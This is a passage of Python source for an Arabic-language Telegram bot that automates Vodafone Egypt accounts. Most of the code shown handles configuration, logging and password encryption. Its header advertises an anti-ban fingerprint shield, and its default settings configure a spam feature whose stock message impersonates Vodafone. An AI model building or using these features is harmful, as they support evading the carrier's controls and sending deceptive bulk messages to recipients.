# -*- coding: utf-8 -*-
"""
================================================================================
            ULTIMATE VODAFONE BOT  —  البوت الشامل لخدمات فودافون
================================================================================
 نسخة موحّدة تدمج كل مميزات البوتات الثلاثة في بوت واحد عالي التحمل:
   • محرك بصمة ثابتة لكل رقم (Anti-Ban Shield)
   • جلسات بدون تسجيل خروج (Zero-Logout) + تجديد تلقائي للتوكن
   • قاعدة بيانات SQLite بوضع WAL
   • واجهة SPA بشاشة واحدة (تعديل نفس الرسالة)
   • لوحة تحكم إدارة كاملة (God Mode)
   • مهام مجدولة 12:01 و 00:05
================================================================================
 القسم 1 : الاستيراد والإعدادات العامة
================================================================================
"""

import asyncio
import base64
import functools
from contextlib import contextmanager
import hashlib
import html
import io
import json
import logging
import os
import random
import re
import signal
import socket
import sqlite3
import string
import sys
import threading
import time
import traceback
import uuid
from collections import defaultdict
from collections import defaultdict
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import parse_qs, quote, urlencode, urlparse
from zoneinfo import ZoneInfo

import aiohttp
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

from telegram import (
    Update,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    BotCommand,
)
from telegram.constants import ParseMode, ChatAction
from telegram.error import BadRequest, Forbidden, RetryAfter, TelegramError
from telegram.ext import (
    Application,
    ApplicationBuilder,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

# ==============================================================================
#  النواة المدمجة (كانت في ultra_core.py): env، مسارات، لوج، تشفير Fernet، backoff
#  ملحوظة: كل الكود ده جوه نفس الملف دلوقتي — مفيش ملفات بايثون تانية مطلوبة.
# ==============================================================================
import base64
import hashlib
import html
import logging
import os
import random
import re
import sqlite3
import sys
import tempfile
import time
import uuid
from pathlib import Path
from typing import Any, Mapping, Optional
from urllib.parse import urljoin, urlparse

try:  # pragma: no cover - يعتمد على البيئة
    from dotenv import load_dotenv
except Exception:  # pragma: no cover
    load_dotenv = None  # type: ignore[assignment]

try:  # pragma: no cover - يعتمد على البيئة
    from cryptography.fernet import Fernet as _Fernet
    from cryptography.fernet import InvalidToken as _InvalidToken
except Exception:  # pragma: no cover
    _Fernet = None  # type: ignore[assignment]

    class _InvalidToken(Exception):  # type: ignore[no-redef]
        pass


LOG_FORMAT = "%(asctime)s | %(levelname)-7s | %(name)s | %(message)s"


# ==============================================================================
#  متغيرات البيئة
# ==============================================================================
def _load_env_file_fallback(path: Path) -> bool:
    """قارئ .env بسيط مدمج (لو python-dotenv مش متثبتة على Pydroid/Termux)."""
    try:
        path = Path(path)
        if not path.is_file():
            return False
        loaded = False
        for raw_line in path.read_text(encoding="utf-8-sig", errors="replace").splitlines():
            line = raw_line.strip()
            if not line or line.startswith("#"):
                continue
            if line.startswith("export "):
                line = line[7:].strip()
            if "=" not in line:
                continue
            key, value = line.split("=", 1)
            key = key.strip()
            value = value.strip()
            if not key or not re.match(r"^[A-Za-z_][A-Za-z0-9_]*$", key):
                continue
            if len(value) >= 2 and value[0] == value[-1] and value[0] in ("'", '"'):
                value = value[1:-1]
            if key not in os.environ:
                os.environ[key] = value
                loaded = True
        return loaded
    except Exception:
        return False


def load_env(base_dir: Optional[Path] = None) -> bool:
    """تحميل .env من مجلد المشروع ثم من مجلد العمل، بدون تجاوز متغيرات النظام."""
    loaded = False
    if load_dotenv is not None:
        try:
            if base_dir is not None:
                loaded = bool(load_dotenv(dotenv_path=Path(base_dir) / ".env", override=False)) or loaded
            loaded = bool(load_dotenv(override=False)) or loaded
        except Exception:
            pass
    else:
        if base_dir is not None:
            loaded = _load_env_file_fallback(Path(base_dir) / ".env") or loaded
        loaded = _load_env_file_fallback(Path.cwd() / ".env") or loaded
    return loaded


def env_bool(name: str, default: bool = False, env: Optional[Mapping[str, str]] = None) -> bool:
    """قراءة علم منطقي من البيئة (1/true/yes/on مقابل 0/false/no/off)."""
    source = os.environ if env is None else env
    raw = source.get(name)
    if raw is None or str(raw).strip() == "":
        return default
    return str(raw).strip().lower() in ("1", "true", "yes", "on", "y")


def env_int(name: str, default: int = 0, env: Optional[Mapping[str, str]] = None) -> int:
    """قراءة رقم صحيح من البيئة مع الرجوع للافتراضي عند الخطأ."""
    source = os.environ if env is None else env
    raw = source.get(name)
    try:
        return int(str(raw).strip()) if raw is not None and str(raw).strip() else default
    except (TypeError, ValueError):
        return default


def redact_proxy(url: str) -> str:
    """إخفاء بيانات اعتماد البروكسي قبل تسجيله في اللوج."""
    raw = (url or "").strip()
    if not raw:
        return "-"
    if "://" not in raw:
        raw = "http://" + raw
    try:
        parsed = urlparse(raw)
        host = parsed.hostname or "?"
        port = f":{parsed.port}" if parsed.port else ""
        scheme = parsed.scheme or "http"
        return f"{scheme}://{host}{port}"
    except Exception:
        return "set"


# ==============================================================================
#  مجلد البيانات (قابل للكتابة على كل الأنظمة)
# ==============================================================================
def is_writable_dir(path: Path) -> bool:
    """يتأكد أن المجلد قابل للإنشاء والكتابة فعلياً (مش مجرد وجوده)."""
    try:
        path.mkdir(parents=True, exist_ok=True)
        if not path.is_dir():
            return False
        probe = path / f".write_probe_{uuid.uuid4().hex[:8]}"
        probe.write_bytes(b"ok")
        try:
            probe.unlink()
        except OSError:
            pass
        return True
    except Exception:
        return False


def resolve_data_dir(base_dir: Path, env: Optional[Mapping[str, str]] = None) -> Path:
    """
    ترتيب اختيار مجلد البيانات:
      1) BOT_DATA_DIR من البيئة (لو محدد).
      2) /data لو موجود على Linux/Android وكان قابل للكتابة (Render / Railway / Docker volume).
      3) ~/.local/share/ultimate_vodafone_bot (Termux / Linux / macOS / Windows).
      4) <base_dir>/data ثم <base_dir>.
      5) مجلد مؤقت كحل أخير.
    """
    source = os.environ if env is None else env
    candidates = []

    raw = (source.get("BOT_DATA_DIR") or "").strip()
    if raw:
        candidates.append(Path(raw).expanduser())

    # لو فيه قاعدة بيانات قديمة جنب البوت نفسه (زي تشغيل Pydroid الحالي)
    # نفضل نكمل عليها بدل ما ننقل لمجلد تاني وتضيع حسابات المستخدم.
    try:
        base_probe = Path(base_dir)
        if (base_probe / "database.db").is_file():
            candidates.append(base_probe)
    except Exception:
        pass

    if os.name == "posix":
        data_mount = Path("/data")
        try:
            if data_mount.is_dir():
                candidates.append(data_mount)
        except OSError:
            pass

        # Pydroid3: تخزين التطبيق الخاص (آمن لـ SQLite/WAL) قبل التخزين المشترك
        for app_dir in (
            Path("/data/user/0/ru.iiec.pydroid3/files"),
            Path("/data/data/ru.iiec.pydroid3/files"),
        ):
            try:
                if app_dir.is_dir():
                    candidates.append(app_dir / "ultimate_vodafone_bot")
            except OSError:
                pass

    try:
        candidates.append(Path.home() / ".local" / "share" / "ultimate_vodafone_bot")
    except Exception:
        pass

    base = Path(base_dir)
    candidates.append(base / "data")
    candidates.append(base)
    candidates.append(Path(tempfile.gettempdir()) / "ultimate_vodafone_bot")

    seen = set()
    for candidate in candidates:
        try:
            resolved = candidate.expanduser().resolve()
        except Exception:
            resolved = candidate
        key = str(resolved)
        if key in seen:
            continue
        seen.add(key)
        if is_writable_dir(resolved):
            return resolved

    raise RuntimeError(
        "مفيش مجلد بيانات قابل للكتابة. حدد BOT_DATA_DIR لمجلد تملك صلاحية الكتابة فيه."
    )


def migrate_legacy_database(base_dir: Path, data_dir: Path) -> bool:
    """
    لو فيه قاعدة قديمة database.db جوار bot.py (الوضع القديم) ومفيش قاعدة في مجلد
    البيانات الجديد، ننسخها بأمان عبر SQLite Backup API (بتشمل بيانات WAL).
    يرجّع True لو حصل ترحيل.
    """
    try:
        src = Path(base_dir) / "database.db"
        dst = Path(data_dir) / "database.db"
        if not src.is_file():
            return False
        if src.resolve() == dst.resolve() or dst.exists():
            return False
        dst.parent.mkdir(parents=True, exist_ok=True)
        src_conn = sqlite3.connect(str(src), timeout=15)
        try:
            dst_conn = sqlite3.connect(str(dst), timeout=15)
            try:
                src_conn.backup(dst_conn)
            finally:
                dst_conn.close()
        finally:
            src_conn.close()
        return True
    except Exception:
        return False


# ==============================================================================
#  الترميز واللوج
# ==============================================================================
def configure_stdio() -> None:
    """إجبار stdout/stderr على UTF-8 مع استبدال أي حرف غير قابل للترميز (بدل الكراش)."""
    for attr in ("stdout", "stderr"):
        stream = getattr(sys, attr, None)
        if stream is None:
            continue
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")  # type: ignore[union-attr]
        except Exception:
            pass


def setup_logging(log_file: Optional[Path] = None, level: int = logging.INFO) -> logging.Logger:
    """إعداد Logging موحّد وآمن على كل الأنظمة، مع fallback للـ console لو الملف غير قابل للكتابة."""
    configure_stdio()
    root = logging.getLogger()
    root.setLevel(level)

    # شيل الهاندلرز اللي الوحدة دي أضافتها قبل كده فقط (آمن مع إعادة الاستدعاء في الاختبارات)
    for handler in list(root.handlers):
        if getattr(handler, "_ultra_handler", False):
            root.removeHandler(handler)

    formatter = logging.Formatter(LOG_FORMAT)
    console = logging.StreamHandler(sys.stdout if sys.stdout is not None else sys.stderr)
    console.setFormatter(formatter)
    console._ultra_handler = True  # type: ignore[attr-defined]
    handlers: list[logging.Handler] = [console]

    if log_file is not None:
        try:
            path = Path(log_file)
            path.parent.mkdir(parents=True, exist_ok=True)
            file_handler = logging.FileHandler(path, encoding="utf-8", errors="replace")
            file_handler.setFormatter(formatter)
            file_handler._ultra_handler = True  # type: ignore[attr-defined]
            handlers.append(file_handler)
        except Exception as exc:  # noqa: BLE001
            try:
                print(f"[logging] تعذر فتح ملف اللوج {log_file}: {exc} — هنكتب على الشاشة فقط", file=sys.stderr)
            except Exception:
                pass

    for handler in handlers:
        root.addHandler(handler)

    # اللوج ما يرميش استثناءات بسبب الترميز أو قناة مقفولة
    logging.raiseExceptions = False
    for noisy in ("httpx", "httpcore", "telegram", "aiohttp", "urllib3"):
        logging.getLogger(noisy).setLevel(logging.WARNING)
    return logging.getLogger("ultimate_bot")


# ==============================================================================
#  التشفير (Fernet + ترحيل الصيغة القديمة)
# ==============================================================================
class CryptoUnavailableError(RuntimeError):
    """مكتبة التشفير غير متاحة على الجهاز."""


def _pycrypto_available() -> bool:
    try:
        from Crypto.Cipher import AES  # noqa: F401
        from Crypto.Util.Padding import pad  # noqa: F401
        return True
    except Exception:
        return False


class _PyCryptoFernet:
    """
    بديل متوافق بايت-ببايت مع Fernet (AES-128-CBC + HMAC-SHA256) باستخدام PyCryptodome.
    بيشتغل تلقائياً لو مكتبة cryptography مش متاحة (مثلاً Pydroid3 / Termux).
    """

    def __init__(self, key: bytes) -> None:
        try:
            raw = base64.urlsafe_b64decode(key)
        except Exception as exc:  # noqa: BLE001
            raise ValueError("مفتاح Fernet مش base64 صالح") from exc
        if len(raw) != 32:
            raise ValueError("مفتاح Fernet لازم يكون 32 بايت")
        self._signing_key = raw[:16]
        self._encryption_key = raw[16:]

    @staticmethod
    def generate_key() -> bytes:
        return base64.urlsafe_b64encode(os.urandom(32))

    def encrypt(self, data: bytes) -> bytes:
        import hmac as _hmac

        from Crypto.Cipher import AES
        from Crypto.Util.Padding import pad

        iv = os.urandom(16)
        padded = pad(bytes(data), AES.block_size, style="pkcs7")
        ciphertext = AES.new(self._encryption_key, AES.MODE_CBC, iv).encrypt(padded)
        payload = b"\x80" + int(time.time()).to_bytes(8, "big") + iv + ciphertext
        mac = _hmac.new(self._signing_key, payload, hashlib.sha256).digest()
        return base64.urlsafe_b64encode(payload + mac)

    def decrypt(self, token: bytes) -> bytes:
        import hmac as _hmac

        from Crypto.Cipher import AES
        from Crypto.Util.Padding import unpad

        try:
            data = base64.urlsafe_b64decode(token)
        except Exception as exc:  # noqa: BLE001
            raise _InvalidToken("token مش base64 صالح") from exc
        if len(data) < 1 + 8 + 16 + 16 + 32 or data[0] != 0x80:
            raise _InvalidToken("token قصير أو إصداره غير مدعوم")
        payload, mac = data[:-32], data[-32:]
        expected = _hmac.new(self._signing_key, payload, hashlib.sha256).digest()
        if not _hmac.compare_digest(mac, expected):
            raise _InvalidToken("التوقيع مش مطابق")
        iv = payload[9:25]
        ciphertext = payload[25:]
        try:
            padded = AES.new(self._encryption_key, AES.MODE_CBC, iv).decrypt(ciphertext)
            return unpad(padded, AES.block_size, style="pkcs7")
        except Exception as exc:  # noqa: BLE001
            raise _InvalidToken("فشل فك التشفير") from exc


def _new_crypto_backend(key: bytes) -> Any:
    if _Fernet is not None:
        return _Fernet(key)
    if _pycrypto_available():
        return _PyCryptoFernet(key)
    return None


def _validate_fernet_key(key: bytes) -> None:
    if _Fernet is not None:
        _Fernet(key)  # يرفع استثناء لو المفتاح مش صالح
        return
    raw = base64.urlsafe_b64decode(key)
    if len(raw) != 32:
        raise ValueError("مفتاح Fernet لازم يكون 32 بايت")


class PasswordCipher:
    """
    تشفير كلمات المرور:
      • الصيغة الجديدة: ``fernet:v1:<token>`` (Fernet: AES-128-CBC + HMAC-SHA256).
      • المفتاح: PASSWORD_ENCRYPTION_KEY من البيئة، وإلا يُولَّد ويُحفظ في
        ``<data_dir>/secret.key`` بصلاحيات 600 — مستقل تماماً عن BOT_TOKEN.
      • الصيغة القديمة (Base64 + XOR بمفتاح مشتق من التوكن): تُفك للترحيل فقط،
        ثم يعيد البوت تشفيرها بـ Fernet تلقائياً.
    """

    PREFIX = "fernet:v1:"

    def __init__(
        self,
        data_dir: Path,
        bot_token: str = "",
        env: Optional[Mapping[str, str]] = None,
    ) -> None:
        self.data_dir = Path(data_dir)
        self.bot_token = (bot_token or "").strip()
        self.env = os.environ if env is None else env
        self.key_path = self.data_dir / "secret.key"
        self._fernet: Any = None
        self._error = ""
        self._init_cipher()

    # ------------------------------------------------------------------ setup
    def _init_cipher(self) -> None:
        if _Fernet is None and not _pycrypto_available():
            self._error = (
                "مفيش مكتبة تشفير متاحة. ثبّت: pip install cryptography "
                "(أو pycryptodome كبديل) — على Termux: pkg install python-cryptography"
            )
            return
        try:
            key = self._resolve_key()
            self._fernet = _new_crypto_backend(key)
            if self._fernet is None:
                self._error = "تعذر تهيئة مكتبة التشفير"
                return
            try:
                os.chmod(self.key_path, 0o600)
            except Exception:
                pass
        except Exception as exc:  # noqa: BLE001
            self._fernet = None
            self._error = f"فشل تجهيز مفتاح التشفير: {type(exc).__name__}: {exc}"

    @staticmethod
    def derive_key(secret: str) -> bytes:
        """تحويل أي عبارة سرية طويلة لمفتاح Fernet صالح (32 بايت base64)."""
        digest = hashlib.sha256(secret.encode("utf-8")).digest()
        return base64.urlsafe_b64encode(digest)

    def _resolve_key(self) -> bytes:
        env_key = (self.env.get("PASSWORD_ENCRYPTION_KEY") or "").strip()
        if env_key:
            raw = env_key.encode("ascii", errors="ignore")
            try:
                _validate_fernet_key(raw)  # مفتاح Fernet صالح جاهز
                return raw
            except Exception:
                return self.derive_key(env_key)

        if self.key_path.exists():
            stored = self.key_path.read_text(encoding="ascii").strip().encode("ascii")
            _validate_fernet_key(stored)  # يرفع استثناء لو الملف تالف
            return stored

        if _Fernet is not None:
            key = _Fernet.generate_key()
        else:
            key = _PyCryptoFernet.generate_key()
        self.data_dir.mkdir(parents=True, exist_ok=True)
        tmp = self.key_path.with_name(f".secret.key.{uuid.uuid4().hex[:6]}.tmp")
        tmp.write_bytes(key)
        try:
            os.chmod(tmp, 0o600)
        except Exception:
            pass
        os.replace(tmp, self.key_path)
        return key

    # ---------------------------------------------------------------- status
    @property
    def available(self) -> bool:
        return self._fernet is not None

    @property
    def error(self) -> str:
        return self._error

    def is_legacy(self, blob: str) -> bool:
        return bool(blob) and not str(blob).startswith(self.PREFIX)

    # --------------------------------------------------------------- encrypt
    def encrypt(self, password: str) -> str:
        if self._fernet is None:
            raise CryptoUnavailableError(self._error or "التشفير غير متاح")
        token = self._fernet.encrypt(str(password).encode("utf-8")).decode("ascii")
        return self.PREFIX + token

    # --------------------------------------------------------------- decrypt
    def _legacy_keys(self) -> list[bytes]:
        names = (
            "PASSWORD_ENCRYPTION_KEY",
            "PASSWORD_ENCRYPTION_KEY_OLD",
            "BOT_TOKEN_OLD",
            "LEGACY_BOT_TOKEN",
        )
        values = [self.bot_token]
        values.extend(self.env.get(name, "") for name in names)
        keys: list[bytes] = []
        for value in values:
            value = (value or "").strip()
            if not value:
                continue
            digest = hashlib.sha256(value.encode("utf-8")).digest()
            if digest not in keys:
                keys.append(digest)
        return keys

    def decrypt(self, blob: str) -> str:
        if not blob:
            return ""
        blob = str(blob).strip()

        if blob.startswith(self.PREFIX):
            if self._fernet is None:
                return ""
            try:
                token = blob[len(self.PREFIX):].encode("ascii")
                return self._fernet.decrypt(token).decode("utf-8")
            except (_InvalidToken, Exception):  # noqa: B014
                return ""

        # ---- الصيغة القديمة: Base64 + XOR (بدون أي مصادقة) ----
        try:
            data = base64.b64decode(blob.encode("ascii"), validate=False)
        except Exception:
            return ""
        for key in self._legacy_keys():
            out = bytes(byte ^ key[i % len(key)] for i, byte in enumerate(data))
            try:
                text = out.decode("utf-8")
            except UnicodeDecodeError:
                continue
            if text and all(ch.isprintable() for ch in text):
                return text
        return ""


# ==============================================================================
#  أدوات مساعدة
# ==============================================================================
def backoff_delay(
    attempt: int,
    base: float = 0.8,
    cap: float = 8.0,
    rng: Optional[Any] = None,
) -> float:
    """تأخير أسّي مع jitter: attempt يبدأ من 0."""
    raw = min(cap, base * (2 ** max(0, int(attempt))))
    generator = rng if rng is not None else random
    return raw * (0.75 + generator.random() * 0.5)


_FORM_ACTION_RE = re.compile(
    r"""<form[^>]*\baction\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))""",
    re.IGNORECASE | re.DOTALL,
)


def extract_form_action(html_text: str, base_url: str) -> str:
    """استخراج رابط إرسال نموذج HTML (يدعم علامات التنصيص المفردة والمزدوجة وغيرها)."""
    match = _FORM_ACTION_RE.search(html_text or "")
    if not match:
        return ""
    action = next((group for group in match.groups() if group is not None), "")
    action = html.unescape(action).strip()
    if not action:
        return ""
    try:
        return urljoin(base_url, action)
    except Exception:
        return action


# ==============================================================================
#  وضع الفحص: python bot.py --doctor
# ==============================================================================
def _run_doctor() -> int:
    """فحص سريع للبيئة والمكتبات وحالة .env واللوج بدون طباعة أي أسرار."""
    import importlib
    import platform
    import tempfile as _tempfile

    configure_stdio()
    print("=" * 60)
    print("🩺 ULTIMATE VODAFONE BOT — فحص البيئة")
    print("=" * 60)
    print(f"Python      : {platform.python_version()} ({sys.platform})")
    print(f"Executable  : {sys.executable}")
    code_dir = Path(__file__).resolve().parent
    print(f"Code dir    : {code_dir}")
    print(f".env        : {'موجود' if (code_dir / '.env').is_file() else 'غير موجود'}")

    token = os.getenv("BOT_TOKEN", "").strip()
    owner = os.getenv("OWNER_ID", "").strip()
    print(f"BOT_TOKEN   : {'مضبوط ✅' if token else 'ناقص ❌'}")
    print(f"OWNER_ID    : {'مضبوط ✅' if owner.isdigit() else 'ناقص/غير رقمي ❌'}")

    try:
        data_dir = resolve_data_dir(code_dir)
        print(f"DATA_DIR    : {data_dir} (قابل للكتابة ✅)")
        for fname in ("database.db", "secret.key", "ultimate_bot.log"):
            print(f"  - {fname}: {'موجود' if (data_dir / fname).exists() else 'لسه مش موجود'}")
    except Exception as exc:  # noqa: BLE001
        data_dir = Path(_tempfile.gettempdir())
        print(f"DATA_DIR    : ❌ {exc}")

    cipher = PasswordCipher(data_dir, token or "x")
    print(f"Crypto      : {'OK ✅' if cipher.available else 'مش متاح ❌ ' + cipher.error}")

    try:
        ZoneInfo("Africa/Cairo")
        zones = "OK ✅"
    except Exception as exc:  # noqa: BLE001
        zones = f"مش متاح ❌ ({type(exc).__name__}) — ثبّت tzdata"
    print(f"Timezone    : {zones}")

    pkgs = [
        "telegram", "requests", "urllib3", "aiohttp", "certifi",
        "curl_cffi", "cryptography", "Crypto", "dotenv", "tzdata",
    ]
    print("Packages:")
    for pkg in pkgs:
        try:
            importlib.import_module(pkg)
            state = "OK"
        except Exception as exc:  # noqa: BLE001
            state = f"MISSING ({type(exc).__name__})"
        print(f"  - {pkg:<12}: {state}")

    proxy = (os.getenv("VODAFONE_PROXY") or "").strip()
    print(f"Proxy       : {redact_proxy(proxy) if proxy else 'بدون'}")
    print(f"SSL_VERIFY  : {env_bool('SSL_VERIFY', True)}")

    log_path = data_dir / "ultimate_bot.log"
    if log_path.is_file():
        print("-" * 60)
        print("آخر 10 أسطر من اللوج (أخفِ الأرقام قبل مشاركتها):")
        try:
            lines = log_path.read_text(encoding="utf-8", errors="replace").splitlines()
            for ln in lines[-10:]:
                print("  " + ln)
        except Exception as exc:  # noqa: BLE001
            print(f"  تعذر قراءة اللوج: {exc}")
    return 0


# تحميل .env من مجلد البوت (بدون تجاوز متغيرات البيئة الحقيقية على السيرفر)
load_env(Path(__file__).resolve().parent)

if "--doctor" in sys.argv:
    _run_doctor()
    raise SystemExit(0)

# كتم تحذيرات شهادات SSL (SSL_VERIFY من البيئة — الافتراضي True)
try:
    import urllib3

    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except Exception:  # noqa: BLE001
    pass

# ==============================================================================
#  التوقيت المحلي (مصر)
# ==============================================================================
try:
    CAIRO_TZ = ZoneInfo("Africa/Cairo")
except Exception:  # لو النظام مش لاقي قاعدة بيانات المناطق الزمنية
    CAIRO_TZ = None


def now_cairo() -> datetime:
    """الوقت الحالي بتوقيت القاهرة بدون معلومات المنطقة (naive)."""
    if CAIRO_TZ is None:
        # fallback محايد عن المنطقة بدل utcnow المهجورة (الأفضل تثبيت حزمة tzdata)
        return (datetime.now(timezone.utc) + timedelta(hours=2)).replace(tzinfo=None)
    return datetime.now(CAIRO_TZ).replace(tzinfo=None)


# ==============================================================================
#  الإعدادات العامة (كل القيم الحساسة من متغيرات البيئة فقط)
# ==============================================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
if not BOT_TOKEN:
    _fatal_msg = (
        "[FATAL] BOT_TOKEN غير موجود!\n"
        "1) انسخ .env.example إلى .env وحط فيه BOT_TOKEN من @BotFather.\n"
        "2) أو اضبط متغير البيئة BOT_TOKEN من لوحة الاستضافة.\n"
        "⚠️ التوكن القديم كان مكتوب داخل الكود ولازم يتغير من @BotFather فوراً."
    )
    print(_fatal_msg, file=sys.stderr)
    raise SystemExit(2)

# مالك البوت (صلاحيات مطلقة) — اضبط OWNER_ID في .env أو في إعدادات الاستضافة
OWNER_ID = env_int("OWNER_ID", 0)

# المسارات: BASE_DIR كود البوت، DATA_DIR مجلد بيانات قابل للكتابة (قاعدة + لوج + مفتاح تشفير)
BASE_DIR = Path(__file__).resolve().parent
DATA_DIR = resolve_data_dir(BASE_DIR)
DB_PATH = DATA_DIR / "database.db"
LOG_FILE = DATA_DIR / "ultimate_bot.log"

# إعدادات الشبكة والأمان من البيئة
SSL_VERIFY = env_bool("SSL_VERIFY", True)             # يفضل true — شهادات فودافون سليمة
TRUST_ENV_PROXY = env_bool("TRUST_ENV_PROXY", False)  # متخلهاش تورّث HTTP_PROXY القديم من السيرفر

TOKEN_REFRESH_THRESHOLD = 300          # ثواني قبل الانتهاء يتم تجديد التوكن
PASSWORD_TTL_HOURS = 72                # مدة حفظ كلمة المرور المشفّرة
TRIAL_HOURS = 1                        # مدة التجربة المجانية
BOT_VERSION = "7.2.0-ULTRA-PRO"

# أسماء الأزرار/الأقسام المتاحة لمنع التعارض
DEFAULT_BOT_SETTINGS = {
    "maintenance_mode": "0",
    "maintenance_message": "🛠️ البوت تحت الصيانة حالياً. جرّب تاني بعد شوية.",
    "free_mode": "1",
    "force_join_enabled": "0",
    "force_join_channels": "[]",
    "bot_username": "",
    "support_contact": "@Q9_TV",
    "broadcast_delay": "0.05",
    "spam_default_count": "50",
    "spam_default_message": "عرض خاص من فودافون",
}

# ==============================================================================
#  اللوج (UTF-8 آمن + fallback لو ملف اللوج غير قابل للكتابة)
# ==============================================================================
logger = setup_logging(LOG_FILE)

# ترحيل قاعدة البيانات القديمة من جوار bot.py إلى مجلد البيانات الجديد (مرة واحدة)
if migrate_legacy_database(BASE_DIR, DATA_DIR):
    logger.info("🗄️ تم ترحيل database.db القديمة إلى %s", DATA_DIR)


def log_action(user_id: int, action: str, details: str = "") -> None:
    logger.info(f"[USER {user_id}] {action} :: {details}")


def admin_log(action: str, details: str = "") -> None:
    logger.info(f"[ADMIN] {action} :: {details}")


# ==============================================================================
#  ثوابت الأنظمة والباقات
# ==============================================================================
SYSTEM_TRANSLATIONS = {
    "14pt_Raya7Balak": "ريح بالك كله 14 قرش",
    "14PTS": "14 قرش",
    "100_100_Mokalamat": "100% مكالمات",
    "Flex_Family_2021": "فليكس فاميلي 2021",
    "Flex_Family_2024": "فليكس فاميلي 2024",
    "Flex_Family_Member": "فليكس فاميلي",
    "Flex_Family": "فليكس فاميلي",
    "Family_Flex": "فليكس فاميلي",
    "Flex_2021": "فليكس 2021",
    "Flex_2024": "فليكس 2024",
    "511": "فليكس 40",
    "513": "فليكس 60",
    "515": "فليكس 90",
    "517": "فليكس 130",
    "523": "فليكس 300",
    "627": "فليكس 45",
    "629": "فليكس 70",
    "631": "فليكس 100",
    "633": "فليكس 150",
    "637": "فليكس 300",
    "14pt": "14 قرش",
}

# باقات فليكس: السعر -> (معرّف الباقة 2021، معرّف الباقة 2024)
FLEX_BUNDLES = {
    46: ("Flex_2021_511", "Flex_2024_627"),
    52: ("Flex_2021_511", "Flex_2024_627"),
    69: ("Flex_2021_513", "Flex_2024_629"),
    80: ("Flex_2021_513", "Flex_2024_629"),
    103: ("Flex_2021_515", "Flex_2024_631"),
    115: ("Flex_2021_515", "Flex_2024_631"),
    150: ("Flex_2021_517", "Flex_2024_633"),
    175: ("Flex_2021_517", "Flex_2024_633"),
    300: ("Flex_2021_523", "Flex_2024_637"),
    345: ("Flex_2021_523", "Flex_2024_637"),
}

# معرّفات المنتجات المشفّرة لباقات فليكس 2024 (من ريكوستات الويب الجديدة)
FLEX_2024_ENC_PRODUCT_IDS = {
    "Flex_2024_627": "ORfERYzAkDaSW4M/Pc5q95v7KgoV6lagcct5ayskG+Vz4lbLO4JTVpeI3TDQfAByGHyGg4i7jkUwXjnAVfWbdUWqqiYSsYL3CvZ+4vSrqqXi3NEdP4i6SoeSG5+ZrhG56w3pKDNGOnGEjoWwR3kesZjj/D8CJqRYbdiKYKrg509EgQzVAgBON2hrmcZXYMIHtDGkC9k3VoBlE1S8PfdNzNNaE/auqnTu32WermUGuATa4Kqyg1kmJr8VzPk75oacnvVyaJk0IevKyZcs8lSQ4zCPXNQlenczG5Wro8TiioZNLJIGDKSD1mu3spT6YBy0X04a1LafdSoiLpNeICBqXn/I7sT3NbF19mmZPlE31e93JmDMx1/q",
    "Flex_2024_629": "xeCkDfxQ7LLy5cAnrZZ/ZmWW5Jy+iXrjnnNAolW5QedQfnpDJQtK51DzqdYI5z1Z4bhFMFMkbBelMqLBBe7wwJPL7AvmcWdLmcuE5x+rHCjILcpMCd334J7kc5VAaStp1NUjqTXZYrn31auHgwJD8PAitAZGVx+bSXqGNwxwbRJGIW16TX0YlMLYbSFIoCTdnzQ59z0hJLYKYFcdc2SxUxGyeZmVqgV93crBXdmL44zdSthO57elZb5NAJ3+/sVgDFnEoyE2AY62C33gZNPdctlmaGJKAIBxgr6eCrZnI28luwVB2a3khggzE/7Is/cAJlm2BJbLnYGJDCDf1kGA36x8KmsqYqzvk8oo6fXo0QM2KJ+wAWrrKA==",
    "Flex_2024_631": "I1fXpK9LHkgDYw+Sm/FJAOjo0P2CMrFoYlQYZ2Cjn+9SF7ODJ1IFJHNSS/yw0+iYlKLDO1vIt5Oi8IrgGc3VN/6oEt8sUcRzaFXU3aF/v5Bzi0Z8xxefPt0rXO3yIPS59w3BYLMinjhtC8678NLUYS8gm2AEnjOL/4B+wbSAgn7QVsuwoT69N0S1LMJ/mU+/+U6dKeNqoaWG4E07pZ5YOGADEj3YnKoLnfrxJIqOqT8eXapCZ+OEz0Jq+JrPv8cSNmyaAfPCnYFCpxR+bj80T85JOI0s1gwV0480UiaHmd+xrod2jDGRalkpgIyoHYLcHDbqpSQiosVq/XlyA6jgLwPLtschjxHTsOsG9trcPWwvp95YnpGGBg==",
    "Flex_2024_633": "b8vXAhvPNO7eHfrJNjU/yP/6hLpqpdwPYJO+bxezGnvCkBxZdJrOighDJmTNmA8saX5zZnSnnD0cQdts8rx7YbsQUxYPMRpYvhyX6sZ/OgdTyid6HSRyPHcd4zYg4GbT7iZEES5LXlSxPTggV3Cu8VF0ito0SPunM8Gx//wlGcuvq+O4aQFiSQYR3DjgjIDf1Ltmr90eS42hcJ2MrxAjjriTLfwxMyXd1gd61JJBqDoK0I+ljVtraarUdnVBT7WRihTybbnCRK3vtgdj7DTxBsbZM2bR6enRevF9vgN3Ry4WZf6sOY5aVtoKWr49k1KkdMi2DfE32T6ywLGF/fdPMTo/TB5DPC915/RfUAdx8bHh1TuDnvuC9w==",
    "Flex_2024_637": "jfdfzgxQ57RCuomMpbEHZ+QpdJK+E6vaLO53NNLgNePfIBGU0VSAvvFM9X7Ey5eHgs87F0rhQg1Bph0WGyeiB3xYh0T+lx3YleStgmjsA0Xnm6GwjKtElYqZktHOGns5NylBP4jo6p7P54NLKNqib2+i+58g24nigHpMDh2aeaMGdy7kwvWEZekVsGffMmgBAjh8FAMPGWvr+3I9rlzLx9wzEftg1jw0eXhXiqcxifC/bDcpjzDE4bRrQ4oiwKl2+f20A2cs0VETfQhPa4zMJAAu1JSxgo1CejPQt7kZXVMsmQ0AVP8hHqf0XXrfm83pIzcnScayflJFJdr7RWacTVbNSFSud0SXuOb5cBKOzNbEImmiNj/Suw==",
}

# رتب التعرفة ومعرفات التعرفة لباقات فليكس 2024
FLEX_2024_TARIFF_INFO = {
